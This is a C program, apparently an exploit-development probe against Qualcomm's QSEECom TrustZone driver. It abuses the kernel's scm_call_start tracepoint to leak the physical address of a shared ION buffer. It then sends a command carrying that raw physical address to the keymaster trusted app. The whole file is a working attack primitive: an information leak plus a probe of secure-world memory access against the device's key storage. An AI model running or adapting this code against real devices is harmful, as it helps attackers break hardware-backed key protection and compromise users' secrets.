/* pa_trace_test.c - derive the physical address of the qseecom shared buffer
 * from the scm:scm_call_start tracepoint.
 *
 * The QSEECom SCM call (TZ_APP_QSAPP_SEND_DATA[_WHITELIST]) carries the
 * physical addresses of the req/rsp buffers in args[1]/args[3].  Since the
 * kernel computes them with __qseecom_uvirt_to_kphys() = sb_phys +
 * (va - user_virt_sb_base), the tracepoint's args[1] gives sb_phys directly
 * when cmd_req_buf is the buffer base (offset 0).
 *
 * The tracepoint prints "(args: arginfo, args[0], args[1], args[2], x5)",
 * i.e. the 3rd printed value is args[1] = req_ptr (physical).
 *
 * Requires: root (init_cred) + tracefs at /sys/kernel/debug/tracing.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/ioctl.h>
#include <sys/mman.h>

#define QSEECOM_IOCTL_GET_QSEOS_VERSION_REQ 0xc004970aUL
#define QSEECOM_IOCTL_APP_LOADED_QUERY_REQ  0xc048970fUL
#define QSEECOM_IOCTL_SEND_CMD_REQ          0xc0209703UL
#define QSEECOM_IOCTL_SET_MEM_PARAM_REQ     0xc0189708UL
#define ION_IOC_ALLOC                       0xc0184900UL
#define DMA_BUF_IOCTL_SYNC                  0x40086200UL

struct qseecom_qseos_app_load_query { char app_name[64]; uint32_t app_id; uint32_t app_arch; };
struct qseecom_send_cmd_req { void *cmd_req_buf; uint32_t cmd_req_len; uint32_t pad; void *resp_buf; uint32_t resp_len; uint32_t pad2; };
struct qseecom_set_sb_mem_param_req { int32_t ifd_data_fd; uint32_t pad; void *virt_sb_base; uint32_t sb_len; uint32_t pad2; };
struct ion_allocation_data { uint64_t len; uint32_t heap_id_mask; uint32_t flags; uint32_t fd; uint32_t unused; };

#define TRACE_DIR "/sys/kernel/debug/tracing"
#define EV_ENABLE TRACE_DIR "/events/scm/scm_call_start/enable"
#define TRACE_FILE TRACE_DIR "/trace"

static int write_str(const char *path, const char *s)
{
    int fd = open(path, O_WRONLY | O_CLOEXEC);
    if (fd < 0) { printf("open %s failed errno=%d\n", path, errno); return -1; }
    ssize_t n = write(fd, s, strlen(s));
    int e = errno;
    close(fd);
    if (n != (ssize_t)strlen(s)) { printf("write %s failed n=%zd errno=%d\n", path, n, e); return -1; }
    return 0;
}

static int read_str(const char *path, char *buf, size_t cap)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    ssize_t n = read(fd, buf, cap - 1);
    close(fd);
    if (n < 0) return -1;
    buf[n] = 0;
    return (int)n;
}

static int trace_enabled_state(void)
{
    char b[16] = {0};
    if (read_str(EV_ENABLE, b, sizeof(b)) <= 0) return -1;
    return b[0] == '1';
}

static int tracing_on_state(void)
{
    char b[16] = {0};
    if (read_str(TRACE_DIR "/tracing_on", b, sizeof(b)) <= 0) return -1;
    return b[0] == '1';
}

/* Parse /sys/kernel/debug/tracing/trace for our pid's SCM call.
 * Returns req_ptr (args[1]) via *out_req, and x5 via *out_x5. */
static int parse_trace_for_req(pid_t pid, uint64_t app_id, uint64_t req_len,
                               uint64_t *out_req, uint64_t *out_x5, int *out_arginfo)
{
    char buf[65536];
    int n = read_str(TRACE_FILE, buf, sizeof(buf));
    if (n <= 0) { printf("read trace failed n=%d errno=%d\n", n, errno); return -1; }
    /* Try full buffer, then tail if truncated. */
    char pidtag[64];
    snprintf(pidtag, sizeof(pidtag), "-%d ", (int)pid);
    char *p = buf;
    int found = 0;
    while (p && *p) {
        char *line = p;
        char *nl = strchr(line, '\n');
        if (nl) *nl = 0;
        if (strstr(line, "scm_call_start:") && strstr(line, pidtag)) {
            char *a = strstr(line, "(args:");
            unsigned long long arginfo = 0, a0 = 0, a1 = 0, a2 = 0, x5 = 0;
            if (a && sscanf(a, "(args: %llx, %llx, %llx, %llx, %llx)",
                            &arginfo, &a0, &a1, &a2, &x5) == 5) {
                printf("TRACE_LINE: %s\n", line);
                if (a0 == app_id && a2 == req_len) {
                    *out_req = a1;
                    *out_x5 = x5;
                    *out_arginfo = (int)arginfo;
                    found = 1;
                } else {
                    printf("TRACE_SKIP a0=%llx a2=%llx\n", a0, a2);
                }
            }
        }
        p = nl ? nl + 1 : NULL;
    }
    if (!found) printf("no matching scm_call_start line for pid %d\n", (int)pid);
    return found ? 0 : -1;
}

int main(int argc, char **argv)
{
    const char *appname = (argc > 1) ? argv[1] : "keymaster64";
    int qfd = open("/dev/qseecom", O_RDWR);
    if (qfd < 0) { printf("open /dev/qseecom failed errno=%d\n", errno); return 1; }
    uint32_t ver = 0;
    ioctl(qfd, QSEECOM_IOCTL_GET_QSEOS_VERSION_REQ, &ver);
    struct qseecom_qseos_app_load_query q;
    memset(&q, 0, sizeof(q));
    strncpy(q.app_name, appname, sizeof(q.app_name) - 1);
    errno = 0;
    int r = ioctl(qfd, QSEECOM_IOCTL_APP_LOADED_QUERY_REQ, &q);
    printf("APP_LOADED_QUERY r=%d errno=%d app_id=%u app_arch=%u\n", r, errno, q.app_id, q.app_arch);
    if (r != 0 && r != -1) return 1;
    if (q.app_id == 0) { printf("app %s not loaded\n", appname); return 1; }

    int ifd = open("/dev/ion", O_RDWR);
    if (ifd < 0) { printf("open /dev/ion failed errno=%d\n", errno); return 1; }
    const size_t SBLEN = 0x4000, DATA_OFF = 0x1000;
    struct ion_allocation_data ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = SBLEN; ad.heap_id_mask = 1u << 27; ad.fd = (uint32_t)-1;
    errno = 0;
    r = ioctl(ifd, ION_IOC_ALLOC, &ad);
    printf("ION_IOC_ALLOC r=%d errno=%d fd=%d\n", r, errno, (int)ad.fd);
    if (r != 0) return 1;
    int alloc_fd = (int)ad.fd;
    void *base = mmap(NULL, SBLEN, PROT_READ | PROT_WRITE, MAP_SHARED, alloc_fd, 0);
    if (base == MAP_FAILED) { printf("mmap failed errno=%d\n", errno); return 1; }
    uint64_t sync_flags = 3;
    ioctl(alloc_fd, DMA_BUF_IOCTL_SYNC, &sync_flags);
    struct qseecom_set_sb_mem_param_req mp;
    memset(&mp, 0, sizeof(mp));
    mp.ifd_data_fd = alloc_fd; mp.virt_sb_base = base; mp.sb_len = (uint32_t)SBLEN;
    errno = 0;
    r = ioctl(qfd, QSEECOM_IOCTL_SET_MEM_PARAM_REQ, &mp);
    printf("SET_MEM_PARAM_REQ r=%d errno=%d\n", r, errno);
    if (r != 0) return 1;
    printf("base va=%p data va=%p\n", base, (uint8_t *)base + DATA_OFF);

    uint32_t *cmd = (uint32_t *)base;
    uint32_t *rsp = (uint32_t *)((uint8_t *)base + 0x40);
    uint8_t *data = (uint8_t *)base + DATA_OFF;
    memset(base, 0, SBLEN);

    /* Save trace state */
    int prev_en = trace_enabled_state();
    int prev_on = tracing_on_state();
    printf("trace state before: enable=%d tracing_on=%d\n", prev_en, prev_on);
    if (write_str(EV_ENABLE, "1\n") != 0) { printf("cannot enable tracepoint\n"); return 1; }
    if (write_str(TRACE_DIR "/tracing_on", "1\n") != 0) { printf("cannot set tracing_on\n"); return 1; }
    write_str(TRACE_FILE, "\n");   /* clear ring buffer */

    /* Phase 1: send a command with addr=0; we only need the SCM call it makes. */
    cmd[0] = 0x202; cmd[1] = 0; cmd[2] = 0x1000;
    rsp[0] = 0xffffffff; rsp[1] = 0; rsp[2] = 0;
    struct qseecom_send_cmd_req scr;
    memset(&scr, 0, sizeof(scr));
    scr.cmd_req_buf = cmd; scr.cmd_req_len = 12; scr.resp_buf = rsp; scr.resp_len = 12;
    errno = 0;
    r = ioctl(qfd, QSEECOM_IOCTL_SEND_CMD_REQ, &scr);
    printf("PHASE1 SEND_CMD r=%d errno=%d resp=%08x %08x %08x\n", r, errno, rsp[0], rsp[1], rsp[2]);

    uint64_t req_phys = 0, x5 = 0; int arginfo = 0;
    if (parse_trace_for_req(getpid(), q.app_id, 12, &req_phys, &x5, &arginfo) != 0) {
        printf("PA leak FAILED\n");
        if (prev_en == 0) write_str(EV_ENABLE, "0\n");
        if (prev_on == 0) write_str(TRACE_DIR "/tracing_on", "0\n");
        return 2;
    }
    uint64_t sb_phys = req_phys;                 /* cmd_req_buf is at base + 0 */
    uint64_t data_phys = sb_phys + DATA_OFF;     /* dma heap: physically contiguous */
    uint64_t rsp_phys_expect = sb_phys + 0x40;
    printf("PA_LEAK req_ptr(sb_phys)=0x%llx arginfo=0x%x x5(extra_argbuf)=0x%llx\n",
           (unsigned long long)sb_phys, arginfo, (unsigned long long)x5);
    printf("data_phys=0x%llx rsp_phys_expect=0x%llx\n",
           (unsigned long long)data_phys, (unsigned long long)rsp_phys_expect);
    printf("sb_phys in qseecom carveout [0x5e400000..0x5f800000): %s\n",
           (sb_phys >= 0x5e400000ULL && sb_phys < 0x5f800000ULL) ? "yes" : "NO");

    /* Put a marker in data, then re-send with the real physical address. */
    memcpy(data, "PARITY-TEST-MARKER", 18);
    memset(data + 18, 0, 32);
    cmd[0] = 0x202; cmd[1] = (uint32_t)data_phys; cmd[2] = 0x1000;
    rsp[0] = 0xffffffff; rsp[1] = 0; rsp[2] = 0;
    errno = 0;
    r = ioctl(qfd, QSEECOM_IOCTL_SEND_CMD_REQ, &scr);
    printf("PHASE2 SEND_CMD addr=0x%08x r=%d errno=%d resp=%08x %08x %08x\n",
           cmd[1], r, errno, rsp[0], rsp[1], rsp[2]);
    printf("PHASE2 data[0..15]=%02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x\n",
           data[0],data[1],data[2],data[3],data[4],data[5],data[6],data[7],
           data[8],data[9],data[10],data[11],data[12],data[13],data[14],data[15]);

    /* restore trace state */
    if (prev_en == 0) write_str(EV_ENABLE, "0\n");
    if (prev_on == 0) write_str(TRACE_DIR "/tracing_on", "0\n");
    return 0;
}
